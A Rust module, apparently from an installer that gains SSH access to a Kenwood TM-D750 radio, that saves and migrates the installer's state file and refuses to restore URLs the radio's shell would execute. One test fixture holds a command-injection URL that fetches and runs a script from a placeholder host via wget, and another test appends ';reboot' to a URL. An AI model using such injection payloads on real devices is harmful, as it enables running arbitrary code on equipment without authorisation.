//! The installer state file.
//!
//! The state records what the installer wrote to the radio: the radio
//! identity, the key path, the original URL and where it belongs, the payload,
//! the backup and installed files, the original password file, and the host key
//! fingerprint. It is JSON with a version number; [`State::load`] reads version
//! 1 too. Saving is atomic (a unique temporary file in the same directory is
//! renamed into place), the file mode is 600 on Unix, and the state directory
//! is created with mode 700.

use std::fs::{self, OpenOptions};
use std::io::{ErrorKind, Write as _};
use std::net::Ipv4Addr;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};

use kenwood_tmd750::{Change, Identity};
use serde::{Deserialize, Serialize};
use serde_json::{Map, Value, json};

use crate::error::{Error, Result};
use crate::key::SshKey;
use crate::url::{UrlSlot, factory_url, field_problem, is_payload, runs_commands};

/// The version field read before the full state shape.
#[derive(Deserialize)]
struct VersionOnly {
    version: u32,
}

/// The radio identity recorded in the state.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[non_exhaustive]
pub struct RadioRecord {
    /// The model reported by the radio.
    pub model: String,
    /// The firmware version reported by the radio.
    pub firmware: String,
    /// The radio type reported by the radio, for example `K,2,1`.
    pub radio_type: String,
    /// The radio's serial number, when known.
    pub serial_number: Option<String>,
    /// The radio's IPv4 address, when known.
    pub ip: Option<Ipv4Addr>,
    /// The radio's WLAN MAC address, when known.
    pub mac: Option<String>,
}

/// The reflector hosts URL that an install replaced.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct UrlRecord {
    /// Where the radio keeps the URL.
    #[serde(flatten)]
    pub slot: UrlSlot,
    /// The URL from before the install, or one that the user has stored since.
    pub original: String,
    /// The payload that the radio can hold. `None` once the original URL is
    /// back.
    pub payload: Option<String>,
}

impl UrlRecord {
    /// The change that puts the original URL back, or the factory URL when
    /// [`Self::refused`] says why the original one stays out.
    ///
    /// # Errors
    ///
    /// Returns [`Error::Value`] when the radio does not take it.
    pub fn put_back(&self) -> Result<Change> {
        self.slot.change(self.restorable())
    }

    /// The URL that [`Self::put_back`] stores.
    pub(crate) fn restorable(&self) -> &str {
        if runs_commands(&self.original) {
            factory_url()
        } else {
            &self.original
        }
    }

    /// Why the original URL does not go back, for the user. `None` when it does.
    ///
    /// The radio's shell can run a part of a URL with a sign such as `;`, `&` or
    /// a space. An install refuses to replace one, but version 0.1.1 did not.
    #[must_use]
    pub fn refused(&self) -> Option<String> {
        runs_commands(&self.original).then(|| {
            format!(
                "The radio's shell can run a part of the original URL, so the factory URL takes its place in the {}. The original one was {:?}; tmd750-repl can store it",
                self.slot, self.original
            )
        })
    }
}

/// What the installer wrote to the radio.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[non_exhaustive]
pub struct State {
    /// The state format version, [`State::VERSION`] for this build.
    pub version: u32,
    /// When the state was created, in filename-safe UTC form.
    pub installed_at: String,
    /// The radio identity.
    pub radio: RadioRecord,
    /// The private SSH key path on the laptop.
    pub key_path: PathBuf,
    /// The SSH port configured for the install, when known.
    #[serde(default)]
    pub ssh_port: Option<u16>,
    /// The public SSH key line installed on the radio.
    pub public_key: String,
    /// The reflector hosts URL.
    pub url: UrlRecord,
    /// The backup with the old URLs of three other host lists of the radio,
    /// where version 0.1.1 left its payload as well. It has no effect there.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub other_lists_backup: Option<String>,
    /// Backup files saved on the laptop.
    pub backup_files: Vec<String>,
    /// Files of an install on the radio, on record before they are written there.
    pub installed_files: Vec<String>,
    /// `/etc/passwd` from before the first install, when that is known.
    pub original_passwd: Option<String>,
    /// The start script of the panel program from before the first install, when
    /// that is known. Its path is [`HEAD_PROFILE`](crate::overlay::HEAD_PROFILE).
    #[serde(default)]
    pub original_head_profile: Option<String>,
    /// Files that did not exist before the install and were added.
    pub added_files: Vec<String>,
    /// The SSH host key fingerprint, when known.
    pub host_key_fingerprint: Option<String>,
}

impl State {
    /// The state format version written by this build.
    pub const VERSION: u32 = 2;

    /// The state file path inside a state directory.
    #[must_use]
    pub fn path(dir: &Path) -> PathBuf {
        dir.join("state.json")
    }

    /// Load the state from a state file path, usually [`State::path`].
    ///
    /// A file of version 1 names no profile and no number. It means URL 1 of PM
    /// Off, the only one that version 0.1.1 wrote.
    ///
    /// # Errors
    ///
    /// Returns [`Error::State`] when the file is missing, has another
    /// version, or fails validation, [`Error::IoPath`] when it cannot be read,
    /// and [`Error::JsonPath`] when it cannot be parsed as the expected JSON
    /// shape.
    pub fn load(path: &Path) -> Result<Self> {
        let text = match fs::read_to_string(path) {
            Ok(text) => text,
            Err(error) if error.kind() == ErrorKind::NotFound => {
                return Err(Error::State(format!(
                    "state file not found: {}",
                    path.display()
                )));
            }
            Err(error) => {
                return Err(Error::IoPath {
                    action: "could not read state file".to_owned(),
                    path: path.to_path_buf(),
                    source: error,
                });
            }
        };
        let unreadable = |source| Error::JsonPath {
            action: "could not parse state file".to_owned(),
            path: path.to_path_buf(),
            source,
        };
        let VersionOnly { version } = serde_json::from_str(&text).map_err(unreadable)?;
        let state: Self = match version {
            1 => serde_json::from_str(&text)
                .and_then(|state| serde_json::from_value(from_version_1(state)))
                .map_err(unreadable)?,
            Self::VERSION => serde_json::from_str(&text).map_err(unreadable)?,
            _ => {
                return Err(Error::State(format!(
                    "unsupported state version {version} in {} (expected {})",
                    path.display(),
                    Self::VERSION
                )));
            }
        };
        state.validate()?;
        Ok(state)
    }

    /// Save the state to a state file path, usually [`State::path`].
    ///
    /// Parent directories are created with mode 700 on Unix. The file is
    /// written to a unique temporary file in the same directory with mode 600
    /// on Unix and renamed into place.
    ///
    /// # Errors
    ///
    /// Returns [`Error::State`] when the state is invalid, [`Error::IoPath`]
    /// when the directory cannot be created, the file cannot be written, or
    /// the rename fails, and [`Error::JsonPath`] when the state cannot be
    /// serialized.
    pub fn save(&self, path: &Path) -> Result<()> {
        self.validate()?;
        if let Some(parent) = path
            .parent()
            .filter(|parent| !parent.as_os_str().is_empty())
        {
            ensure_dir(parent)?;
        }
        let mut json = serde_json::to_string_pretty(self).map_err(|source| Error::JsonPath {
            action: "could not serialize state".to_owned(),
            path: path.to_path_buf(),
            source,
        })?;
        json.push('\n');
        let (temp, mut file) = create_temp(path)?;
        let write_result = (|| -> std::io::Result<()> {
            file.write_all(json.as_bytes())?;
            #[cfg(unix)]
            {
                use std::os::unix::fs::PermissionsExt as _;
                file.set_permissions(fs::Permissions::from_mode(0o600))?;
            }
            file.sync_all()?;
            Ok(())
        })();
        if let Err(error) = write_result {
            drop(file);
            drop(fs::remove_file(&temp));
            return Err(Error::IoPath {
                action: "could not write state file".to_owned(),
                path: temp,
                source: error,
            });
        }
        drop(file);
        fs::rename(&temp, path).map_err(|error| {
            drop(fs::remove_file(&temp));
            Error::IoPath {
                action: "could not replace state file".to_owned(),
                path: path.to_path_buf(),
                source: error,
            }
        })?;
        #[cfg(unix)]
        sync_parent(path);
        Ok(())
    }

    /// Check the state version and field invariants.
    ///
    /// # Errors
    ///
    /// Returns [`Error::State`] when the version is not [`State::VERSION`],
    /// `ssh_port` is zero, a URL is too long or not printable ASCII, the key
    /// path is not valid UTF-8, or the public key is empty.
    pub fn validate(&self) -> Result<()> {
        if self.version != Self::VERSION {
            return Err(Error::State(format!(
                "unsupported state version {} (expected {})",
                self.version,
                Self::VERSION
            )));
        }
        if self.ssh_port == Some(0) {
            return Err(Error::State(
                "ssh_port must be between 1 and 65535".to_owned(),
            ));
        }
        validate_field("url.original", &self.url.original)?;
        if let Some(payload) = &self.url.payload {
            validate_field("url.payload", payload)?;
        }
        if self.key_path.to_str().is_none() {
            return Err(Error::State(format!(
                "key_path is not valid UTF-8: {}",
                self.key_path.display()
            )));
        }
        if self.public_key.trim().is_empty() {
            return Err(Error::State("public_key is empty".to_owned()));
        }
        Ok(())
    }

    /// The state of an install that begins on `radio`.
    ///
    /// What `previous`, the state of an earlier install, says of the radio stays
    /// until a step of this install replaces it. That includes the key and the
    /// port of the SSH server while the files of the earlier install are there.
    ///
    /// # Errors
    ///
    /// Returns the errors of [`Self::validate`].
    pub fn begin(
        previous: Option<&Self>,
        radio: &Identity,
        key: &SshKey,
        ssh_port: u16,
        url: UrlRecord,
    ) -> Result<Self> {
        let mut state = Self {
            version: Self::VERSION,
            installed_at: timestamp(),
            radio: RadioRecord {
                model: radio.model.to_string(),
                firmware: radio.firmware.to_string(),
                radio_type: radio.radio_type.to_string(),
                serial_number: None,
                ip: previous.and_then(|state| state.radio.ip),
                mac: previous.and_then(|state| state.radio.mac.clone()),
            },
            key_path: key.private_path.clone(),
            ssh_port: Some(ssh_port),
            public_key: key.public_key.clone(),
            url,
            other_lists_backup: None,
            backup_files: Vec::new(),
            installed_files: Vec::new(),
            original_passwd: None,
            original_head_profile: None,
            added_files: Vec::new(),
            host_key_fingerprint: None,
        };
        if let Some(previous) = previous {
            state = Self {
                installed_at: state.installed_at,
                radio: state.radio,
                url: state.url,
                ..previous.clone()
            };
            if !state.is_installed() {
                state.set_key(key);
                state.ssh_port = Some(ssh_port);
            }
        }
        state.validate()?;
        Ok(state)
    }

    /// Whether the state names files of an install on the radio.
    #[must_use]
    pub const fn is_installed(&self) -> bool {
        !(self.installed_files.is_empty() && self.added_files.is_empty())
    }

    /// Record the key that the radio accepts.
    pub(crate) fn set_key(&mut self, key: &SshKey) {
        self.key_path.clone_from(&key.private_path);
        self.public_key.clone_from(&key.public_key);
    }

    /// Save this state in a state directory of its own inside `dir`, because the
    /// state in `dir` is to be that of another radio. Returns the directory, which
    /// is named after the MAC address.
    ///
    /// # Errors
    ///
    /// Returns the errors of [`Self::save`].
    pub(crate) fn save_aside(&self, dir: &Path) -> Result<PathBuf> {
        let mac = self.radio.mac.as_deref().unwrap_or("unknown");
        let own_dir = dir.join(format!("radio-{}", mac.replace(':', "")));
        self.save(&Self::path(&own_dir))?;
        Ok(own_dir)
    }

    /// Clear the per-install fields after an uninstall.
    ///
    /// The radio identity, key path, public key, original URL, and backup
    /// history are kept.
    pub fn clear_install_fields(&mut self) {
        self.installed_files.clear();
        self.added_files.clear();
        self.original_passwd = None;
        self.original_head_profile = None;
        self.host_key_fingerprint = None;
    }
}

/// Give a state of version 1 the shape of version 2.
///
/// As long as it names a payload, or the original was a payload, the URLs of
/// three other host lists hold that payload too. The old ones are in the backup
/// of the first URL write after the last restore.
fn from_version_1(mut state: Map<String, Value>) -> Value {
    let original = state.remove("original_primary_field").unwrap_or_default();
    let original_text = original.as_str().map(str::to_owned);
    let original_is_payload = original_text.as_deref().is_some_and(is_payload);
    // Version 0.1.1 took what an unknown install had left for the original.
    let original = if original_is_payload {
        factory_url().into()
    } else {
        original
    };
    let mut payload = state.remove("injected_payload").unwrap_or_default();
    if original_is_payload && payload.is_null() {
        payload = original_text.unwrap_or_default().into();
    }
    if !payload.is_null() || original_is_payload {
        let backups = state.get("backup_files").and_then(Value::as_array);
        let is = |file: &Value, kind| {
            file.as_str().is_some_and(|path| {
                let name = path.rsplit(['/', '\\']).next().unwrap_or(path);
                name.contains(kind)
            })
        };
        let first_write = backups.and_then(|files| {
            let events: Vec<&Value> = files
                .iter()
                .filter(|file| is(file, "url-write-") || is(file, "url-restore-"))
                .collect();
            let last = *events.last()?;
            if is(last, "url-restore-") {
                let last_restore = events.iter().rposition(|file| is(file, "url-restore-"))?;
                let start = events
                    .iter()
                    .take(last_restore)
                    .enumerate()
                    .filter(|(_, file)| is(file, "url-restore-"))
                    .map(|(index, _)| index)
                    .next_back()
                    .map_or(0, |index| index + 1);
                events
                    .iter()
                    .skip(start)
                    .take(last_restore - start)
                    .find(|file| is(file, "url-write-"))
                    .copied()
            } else {
                let start = events
                    .iter()
                    .rposition(|file| is(file, "url-restore-"))
                    .map_or(0, |index| index + 1);
                events
                    .iter()
                    .skip(start)
                    .find(|file| is(file, "url-write-"))
                    .copied()
            }
        });
        if let Some(first_write) = first_write {
            let _none = state.insert("other_lists_backup".to_owned(), first_write.clone());
        }
    }
    let url = json!({
        "profile": "PM Off",
        "number": 1,
        "original": original,
        "payload": payload,
    });
    let _none = state.insert("url".to_owned(), url);
    let _version_1 = state.insert("version".to_owned(), State::VERSION.into());
    Value::Object(state)
}

/// The directory for backup files inside a state directory.
#[must_use]
pub fn backups_dir(dir: &Path) -> PathBuf {
    dir.join("backups")
}

/// Create a state directory with mode 700 on Unix when it is missing.
///
/// Existing directories keep their mode.
///
/// # Errors
///
/// Returns [`Error::IoPath`] when the directory cannot be created.
pub fn ensure_dir(path: &Path) -> Result<()> {
    #[cfg(unix)]
    {
        use std::os::unix::fs::DirBuilderExt as _;
        let mut builder = fs::DirBuilder::new();
        let _ = builder.recursive(true).mode(0o700);
        builder.create(path).map_err(|error| Error::IoPath {
            action: "could not create directory".to_owned(),
            path: path.to_path_buf(),
            source: error,
        })?;
    }
    #[cfg(not(unix))]
    {
        fs::create_dir_all(path).map_err(|error| Error::IoPath {
            action: "could not create directory".to_owned(),
            path: path.to_path_buf(),
            source: error,
        })?;
    }
    Ok(())
}

/// The current UTC time as a filename-safe stamp, for example
/// `20261225T170304Z`.
#[must_use]
pub fn timestamp() -> String {
    let now = time::OffsetDateTime::now_utc();
    format!(
        "{:04}{:02}{:02}T{:02}{:02}{:02}Z",
        now.year(),
        u8::from(now.month()),
        now.day(),
        now.hour(),
        now.minute(),
        now.second()
    )
}

/// A unique filename-safe stamp for backups, for example
/// `20261225T170304Z-12345-0`.
#[must_use]
pub fn backup_stamp() -> String {
    static COUNTER: AtomicU64 = AtomicU64::new(0);
    let counter = COUNTER.fetch_add(1, Ordering::Relaxed);
    format!("{}-{}-{counter}", timestamp(), std::process::id())
}

/// Check that a URL field text fits the 96-byte printable ASCII field.
fn validate_field(name: &str, value: &str) -> Result<()> {
    if let Some(problem) = field_problem(value) {
        return Err(Error::State(format!("{name} {problem}")));
    }
    Ok(())
}

/// Create a unique temporary file next to a state file path.
fn create_temp(path: &Path) -> Result<(PathBuf, fs::File)> {
    for _ in 0..10 {
        let temp = temp_path(path);
        let mut options = OpenOptions::new();
        let _ = options.write(true).create_new(true);
        #[cfg(unix)]
        {
            use std::os::unix::fs::OpenOptionsExt as _;
            let _ = options.mode(0o600);
        }
        match options.open(&temp) {
            Ok(file) => return Ok((temp, file)),
            Err(error) if error.kind() == ErrorKind::AlreadyExists => {}
            Err(error) => {
                return Err(Error::IoPath {
                    action: "could not create temporary state file".to_owned(),
                    path: temp,
                    source: error,
                });
            }
        }
    }
    Err(Error::State(format!(
        "could not create a unique temporary state file next to {}",
        path.display()
    )))
}

/// The temporary file path next to a state file path.
#[must_use]
fn temp_path(path: &Path) -> PathBuf {
    static COUNTER: AtomicU64 = AtomicU64::new(0);
    let counter = COUNTER.fetch_add(1, Ordering::Relaxed);
    let name = format!(".tmd750-state-{}-{counter}.tmp", std::process::id());
    path.with_file_name(name)
}

/// Sync the parent directory of a state file on Unix.
#[cfg(unix)]
fn sync_parent(path: &Path) {
    if let Some(parent) = path
        .parent()
        .filter(|parent| !parent.as_os_str().is_empty())
        && let Ok(directory) = fs::File::open(parent)
    {
        drop(directory.sync_all());
    }
}

#[cfg(test)]
pub(crate) mod tests {
    #[cfg(unix)]
    use std::os::unix::fs::PermissionsExt as _;

    use super::*;
    use crate::url::URL_FIELD_LEN;
    use kenwood_tmd750::Profile;
    use kenwood_tmd750::types::{FirmwareIdentity, RadioModel, RadioType};
    use tempfile::tempdir;

    const URL: &str = "http://xlx.example/xlx_hostfile.txt";

    /// Begin an install that replaces `original` with `payload`.
    fn begin(previous: Option<&State>, original: &str, payload: &str) -> Result<State> {
        let radio = Identity {
            model: RadioModel::TmD750,
            firmware: FirmwareIdentity::new("1.02").unwrap(),
            radio_type: RadioType::new("K,2,1").unwrap(),
        };
        let key = SshKey {
            private_path: PathBuf::from("/tmp/tmd750-linux_ed25519"),
            public_path: PathBuf::from("/tmp/tmd750-linux_ed25519.pub"),
            public_key: "ssh-ed25519 AAAA test tmd750-linux".to_owned(),
            fingerprint: "SHA256:key".to_owned(),
        };
        let url = UrlRecord {
            slot: UrlSlot::new(Profile::Pm1, 2).unwrap(),
            original: original.to_owned(),
            payload: Some(payload.to_owned()),
        };
        State::begin(previous, &radio, &key, 22, url)
    }

    /// The state of an install that has just begun.
    pub(crate) fn sample_state() -> State {
        begin(None, URL, "payload").unwrap()
    }

    /// A state file of version 0.1.1.
    fn version_1(payload: &Value, backups: &[&str]) -> String {
        version_1_with_original(URL, payload, backups)
    }

    /// A state file of version 0.1.1 with an explicit original URL field.
    fn version_1_with_original(original: &str, payload: &Value, backups: &[&str]) -> String {
        json!({
            "version": 1,
            "installed_at": "20261225T170304Z",
            "radio": {
                "model": "TM-D750",
                "firmware": "1.03",
                "radio_type": "K,2,1",
                "ip": "192.168.1.42",
                "mac": null
            },
            "key_path": "/tmp/key",
            "public_key": "ssh-ed25519 AAAA",
            "original_primary_field": original,
            "original_copies": ["a", "b", "c"],
            "injected_payload": payload,
            "backup_files": backups,
            "installed_files": ["/etc/dropbear/dropbear"],
            "p19_backup_dir": null,
            "original_passwd": null,
            "added_files": [],
            "host_key_fingerprint": null
        })
        .to_string()
    }

    fn load_text(text: &str) -> Result<State> {
        let dir = tempdir().unwrap();
        let path = State::path(dir.path());
        fs::write(&path, text).unwrap();
        State::load(&path)
    }

    fn temp_files(dir: &Path) -> Vec<String> {
        fs::read_dir(dir)
            .unwrap()
            .filter_map(Result::ok)
            .map(|entry| entry.file_name().to_string_lossy().into_owned())
            .filter(|name| name.contains(".tmp"))
            .collect()
    }

    #[test]
    fn timestamp_is_filename_safe_utc() {
        let stamp = timestamp();
        assert_eq!(stamp.len(), 16, "stamp length: {stamp}");
        let bytes = stamp.as_bytes();
        assert_eq!(bytes[8], b'T', "date and time separator: {stamp}");
        assert_eq!(bytes[15], b'Z', "UTC suffix: {stamp}");
        for (index, byte) in bytes.iter().enumerate() {
            if index == 8 || index == 15 {
                continue;
            }
            assert!(byte.is_ascii_digit(), "digit at {index} in {stamp}");
        }
    }

    #[test]
    fn backup_stamp_is_unique_and_filename_safe() {
        let first = backup_stamp();
        let second = backup_stamp();
        assert_ne!(first, second, "backup stamps should be unique");
        assert!(
            first
                .bytes()
                .all(|byte| byte.is_ascii_alphanumeric() || byte == b'-'),
            "backup stamp should be filename-safe: {first}"
        );
    }

    #[test]
    fn a_first_install_has_only_its_own_entries() {
        let state = sample_state();
        assert_eq!(state.version, 2, "version");
        assert!(!state.installed_at.is_empty(), "installed_at is set");
        assert_eq!(state.radio.model, "TM-D750", "model");
        assert_eq!(state.radio.firmware, "1.02", "firmware");
        assert_eq!(state.radio.radio_type, "K,2,1", "radio type");
        assert_eq!(state.radio.ip, None, "no address yet");
        assert_eq!(
            state.key_path,
            PathBuf::from("/tmp/tmd750-linux_ed25519"),
            "key path"
        );
        assert_eq!(state.ssh_port, Some(22), "SSH port");
        assert_eq!(state.url.original, URL, "original URL");
        assert_eq!(state.url.payload.as_deref(), Some("payload"), "payload");
        assert_eq!(state.other_lists_backup, None, "no other lists");
        assert!(state.backup_files.is_empty(), "no backups yet");
        assert!(state.installed_files.is_empty(), "no installed files yet");
    }

    /// The state of a finished install, with an entry in every field.
    pub(crate) fn installed_state() -> State {
        let mut state = sample_state();
        state.radio.ip = Some(Ipv4Addr::new(192, 168, 1, 42));
        state.radio.mac = Some("aa:bb:cc:dd:ee:ff".to_owned());
        state.key_path = PathBuf::from("/tmp/old");
        state.public_key = "ssh-ed25519 OLD".to_owned();
        state.ssh_port = Some(2222);
        state.url.payload = None;
        state.other_lists_backup = Some("old.d750".to_owned());
        state.backup_files.push("old.d750".to_owned());
        state.installed_files.push("/etc/old".to_owned());
        state.added_files.push("/etc/shadow".to_owned());
        state.original_passwd = Some("old".to_owned());
        state.original_head_profile = Some("old script".to_owned());
        state.host_key_fingerprint = Some("SHA256:old".to_owned());
        state
    }

    #[test]
    fn a_later_install_keeps_what_the_earlier_one_recorded() {
        let mut previous = installed_state();
        let state = begin(Some(&previous), "http://other.example/", "other payload").unwrap();
        assert_eq!(state.url.original, "http://other.example/", "original URL");
        assert_eq!(state.url.payload.as_deref(), Some("other payload"), "URL");
        let expected = State {
            installed_at: state.installed_at.clone(),
            url: state.url.clone(),
            ..previous.clone()
        };
        assert_eq!(state, expected, "the rest is what the radio has");

        previous.clear_install_fields();
        let state = begin(Some(&previous), URL, "payload").unwrap();
        assert!(!state.is_installed(), "nothing is installed");
        assert_eq!(state.radio, previous.radio, "addresses");
        assert_eq!(state.backup_files, ["old.d750"], "backups");
        let fresh = sample_state();
        assert_eq!(state.key_path, fresh.key_path, "the key of this install");
        assert_eq!(state.public_key, fresh.public_key, "its public key");
        assert_eq!(state.ssh_port, fresh.ssh_port, "its port");
    }

    #[test]
    fn a_state_that_makes_room_for_another_radio_is_kept() {
        let dir = tempdir().unwrap();
        let state = installed_state();
        let aside = state.save_aside(dir.path()).unwrap();
        assert_eq!(aside, dir.path().join("radio-aabbccddeeff"), "directory");
        let loaded = State::load(&State::path(&aside)).unwrap();
        assert_eq!(loaded, state, "it is a state directory of its own");
    }

    #[test]
    fn an_original_url_that_runs_commands_does_not_go_back() {
        let mut url = sample_state().url;
        assert_eq!(url.refused(), None, "a plain URL goes back");
        assert_eq!(url.put_back().unwrap(), url.slot.change(URL).unwrap(), "it");

        url.original = "http://example.test/x;reboot".to_owned();
        let refused = url.refused().unwrap();
        for part in ["http://example.test/x;reboot", "factory URL", "tmd750-repl"] {
            assert!(refused.contains(part), "{part} is named: {refused}");
        }
        let factory = url.slot.change(factory_url()).unwrap();
        assert_eq!(url.put_back().unwrap(), factory, "the factory URL does");
    }

    #[test]
    fn a_url_has_to_fit_the_radio() {
        let longest = "x".repeat(URL_FIELD_LEN);
        assert!(
            begin(None, &longest, &longest).is_ok(),
            "exactly 96 bytes fit"
        );
        for (original, payload, name) in [
            (format!("{longest}x"), "payload", "url.original"),
            ("bad\u{7f}".to_owned(), "payload", "url.original"),
            (URL.to_owned(), "bad\u{e9}", "url.payload"),
        ] {
            let error = begin(None, &original, payload).unwrap_err();
            assert!(
                matches!(&error, Error::State(text) if text.starts_with(name)),
                "{name} is rejected: {error}"
            );
        }
    }

    #[test]
    fn path_is_state_json_in_the_directory() {
        let dir = Path::new("/tmp/tmd750-state");
        assert_eq!(
            State::path(dir),
            PathBuf::from("/tmp/tmd750-state/state.json"),
            "state file path"
        );
    }

    #[test]
    fn save_and_load_round_trip() {
        let dir = tempdir().unwrap();
        let state_dir = dir.path().join("nested").join("state");
        let path = State::path(&state_dir);
        let mut state = sample_state();
        state.backup_files.push("backup.d750".to_owned());
        state
            .installed_files
            .push("/etc/dropbear/dropbear".to_owned());
        state.original_passwd = Some("root:x:0:0:root:/home/root:/bin/sh\n".to_owned());
        state.original_head_profile = Some("#APL\u{8d77}\u{52d5}\r\necho \"1\"\n".to_owned());
        state
            .added_files
            .push("/etc/ld.so.conf.d/armhf.conf".to_owned());
        state.host_key_fingerprint = Some("SHA256:abc".to_owned());
        state.ssh_port = Some(2222);
        state.save(&path).unwrap();
        assert!(path.exists(), "state file exists");
        assert!(
            temp_files(&state_dir).is_empty(),
            "temporary file was renamed"
        );
        #[cfg(unix)]
        {
            let mode = fs::metadata(&path).unwrap().permissions().mode() & 0o777;
            assert_eq!(mode, 0o600, "state file mode is 600");
            let dir_mode = fs::metadata(&state_dir).unwrap().permissions().mode() & 0o777;
            assert_eq!(dir_mode, 0o700, "state directory mode is 700");
        }
        let loaded = State::load(&path).unwrap();
        assert_eq!(loaded, state, "state round trip");
    }

    #[test]
    fn save_overwrites_an_existing_file() {
        let dir = tempdir().unwrap();
        let path = State::path(dir.path());
        let mut state = sample_state();
        state.save(&path).unwrap();
        state.host_key_fingerprint = Some("SHA256:changed".to_owned());
        state.save(&path).unwrap();
        let loaded = State::load(&path).unwrap();
        assert_eq!(loaded, state, "second save replaced the file");
    }

    #[test]
    fn save_rejects_invalid_state() {
        let dir = tempdir().unwrap();
        let path = State::path(dir.path());
        let mut state = sample_state();
        state.ssh_port = Some(0);
        let error = state.save(&path).unwrap_err();
        assert!(
            matches!(&error, Error::State(_)),
            "zero ssh_port is rejected on save: {error}"
        );
        assert!(!path.exists(), "invalid state is not written");
    }

    #[test]
    fn load_reports_missing_wrong_version_and_invalid_json() {
        let dir = tempdir().unwrap();
        let path = State::path(dir.path());
        let error = State::load(&path).unwrap_err();
        assert!(
            matches!(&error, Error::State(_)),
            "missing state file is a state error: {error}"
        );
        fs::write(&path, r#"{"version": 3, "renamed": true}"#).unwrap();
        let error = State::load(&path).unwrap_err();
        assert!(
            matches!(&error, Error::State(_)),
            "wrong version is a state error: {error}"
        );
        assert!(
            error.to_string().contains("unsupported state version 3"),
            "wrong version is named before the full shape: {error}"
        );
        fs::write(&path, "not json").unwrap();
        let error = State::load(&path).unwrap_err();
        assert!(
            matches!(&error, Error::JsonPath { .. }),
            "invalid JSON is a JSON error: {error}"
        );
    }

    #[test]
    fn load_rejects_zero_ssh_port_and_invalid_fields() {
        let mut state = sample_state();
        state.ssh_port = Some(0);
        let error = load_text(&serde_json::to_string(&state).unwrap()).unwrap_err();
        assert!(
            matches!(&error, Error::State(_)),
            "zero ssh_port is rejected on load: {error}"
        );

        let mut state = sample_state();
        state.url.original = "bad\u{7f}".to_owned();
        let error = load_text(&serde_json::to_string(&state).unwrap()).unwrap_err();
        assert!(
            matches!(&error, Error::State(text) if text.contains("url.original")),
            "an invalid URL is named: {error}"
        );
    }

    #[test]
    fn load_reads_the_documented_field_names() {
        let json = r#"{
            "version": 2,
            "installed_at": "20261225T170304Z",
            "radio": {
                "model": "TM-D750",
                "firmware": "1.03",
                "radio_type": "K,2,1",
                "ip": "192.168.1.42",
                "mac": null
            },
            "key_path": "/tmp/key",
            "ssh_port": 22,
            "public_key": "ssh-ed25519 AAAA",
            "url": {
                "profile": "PM1",
                "number": 2,
                "original": "http://xlx.example/xlx_hostfile.txt",
                "payload": null
            },
            "backup_files": [],
            "installed_files": [],
            "original_passwd": "root:x:0:0:root:/home/root:/bin/sh\n",
            "original_head_profile": "script\n",
            "added_files": [],
            "host_key_fingerprint": null,
            "unknown_field": true
        }"#;
        let state = load_text(json).unwrap();
        assert_eq!(state.installed_at, "20261225T170304Z", "installed_at");
        assert_eq!(state.radio.firmware, "1.03", "firmware");
        assert_eq!(
            state.radio.ip,
            Some(Ipv4Addr::new(192, 168, 1, 42)),
            "radio ip"
        );
        assert_eq!(state.radio.mac, None, "radio mac");
        let url = UrlRecord {
            slot: UrlSlot::new(Profile::Pm1, 2).unwrap(),
            original: URL.to_owned(),
            payload: None,
        };
        assert_eq!(state.url, url, "URL");
        let passwd = state.original_passwd.as_deref();
        assert_eq!(
            passwd,
            Some("root:x:0:0:root:/home/root:/bin/sh\n"),
            "passwd"
        );
        let profile = state.original_head_profile.as_deref();
        assert_eq!(profile, Some("script\n"), "the start script");
    }

    #[test]
    fn a_state_of_version_0_2_0_loads_without_the_start_script() {
        let dir = tempdir().unwrap();
        let path = State::path(dir.path());
        let state = installed_state();
        state.save(&path).unwrap();
        let text = fs::read_to_string(&path).unwrap();
        let mut file: Map<String, Value> = serde_json::from_str(&text).unwrap();
        let _script = file.remove("original_head_profile").unwrap();
        let backup = "/etc/dropbear.backup-20261225T170304Z";
        let _none = file.insert("p19_backup_dir".to_owned(), backup.into());

        let loaded = load_text(&Value::Object(file).to_string()).unwrap();
        let expected = State {
            original_head_profile: None,
            ..state
        };
        assert_eq!(loaded, expected, "the rest is there");
    }

    #[test]
    fn version_1_means_the_first_url_of_pm_off() {
        let text = version_1(&Value::Null, &["url-write-1.d750", "url-restore-1.d750"]);
        let state = load_text(&text).unwrap();
        let url = UrlRecord {
            slot: UrlSlot::new(Profile::PmOff, 1).unwrap(),
            original: URL.to_owned(),
            payload: None,
        };
        assert_eq!(state.url, url, "URL 1 of PM Off");
        assert_eq!(state.version, State::VERSION, "it is saved as version 2");
        assert_eq!(state.ssh_port, None, "a file without ssh_port loads");
        assert_eq!(state.installed_files, ["/etc/dropbear/dropbear"], "files");
        assert_eq!(
            state.other_lists_backup, None,
            "a restored radio has no payload in its other lists"
        );
    }

    #[test]
    fn version_1_with_a_payload_as_original_keeps_it_to_restore() {
        let payload = "'http://192.0.2.1:80/x';wget -qO /tmp/p http://192.0.2.1:80/p;. /tmp/p";
        let backups = [
            "/tmp/url-restore-state/url-write-1.d750",
            "/tmp/url-restore-state/url-restore-1.d750",
        ];
        let text = version_1_with_original(payload, &Value::Null, &backups);
        let state = load_text(&text).unwrap();
        assert_eq!(state.url.original, factory_url(), "the factory URL");
        assert_eq!(
            state.url.payload.as_deref(),
            Some(payload),
            "the radio still holds the old payload"
        );
        assert_eq!(
            state.other_lists_backup.as_deref(),
            Some("/tmp/url-restore-state/url-write-1.d750"),
            "the backup before the last restore"
        );
    }

    #[test]
    fn version_1_with_a_payload_names_the_backup_of_the_other_lists() {
        let backups = [
            "settings-1.d750",
            "url-write-1.d750",
            "url-restore-1.d750",
            "url-write-2.d750",
            "url-write-3.d750",
        ];
        let state = load_text(&version_1(&json!("payload"), &backups)).unwrap();
        assert_eq!(state.url.payload.as_deref(), Some("payload"), "payload");
        assert_eq!(
            state.other_lists_backup.as_deref(),
            Some("url-write-2.d750"),
            "the first write after the last restore"
        );
        let saved = serde_json::to_string(&state).unwrap();
        assert_eq!(load_text(&saved).unwrap(), state, "kept in version 2");
    }

    #[test]
    fn temp_paths_are_unique() {
        let path = Path::new("/tmp/state.json");
        let first = temp_path(path);
        let second = temp_path(path);
        assert_ne!(first, second, "temporary paths should be unique");
        assert_eq!(
            first.parent(),
            path.parent(),
            "temporary file stays in the same directory"
        );
    }
}
